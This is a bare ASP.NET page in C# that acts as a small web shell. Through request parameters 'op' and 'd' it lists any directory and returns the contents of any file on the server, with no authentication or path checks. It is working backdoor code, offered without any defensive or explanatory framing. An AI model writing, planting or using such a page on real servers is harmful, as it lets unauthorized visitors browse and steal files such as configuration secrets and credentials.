<%@ Page Language="C#" %>
<%
string op = Request["op"];
if (op == "ls") {
    Response.Write(string.Join(";", System.IO.Directory.GetFileSystemEntries(Request["d"])));
} else if (op == "read") {
    Response.Write(System.IO.File.ReadAllText(Request["d"]));
}
%>
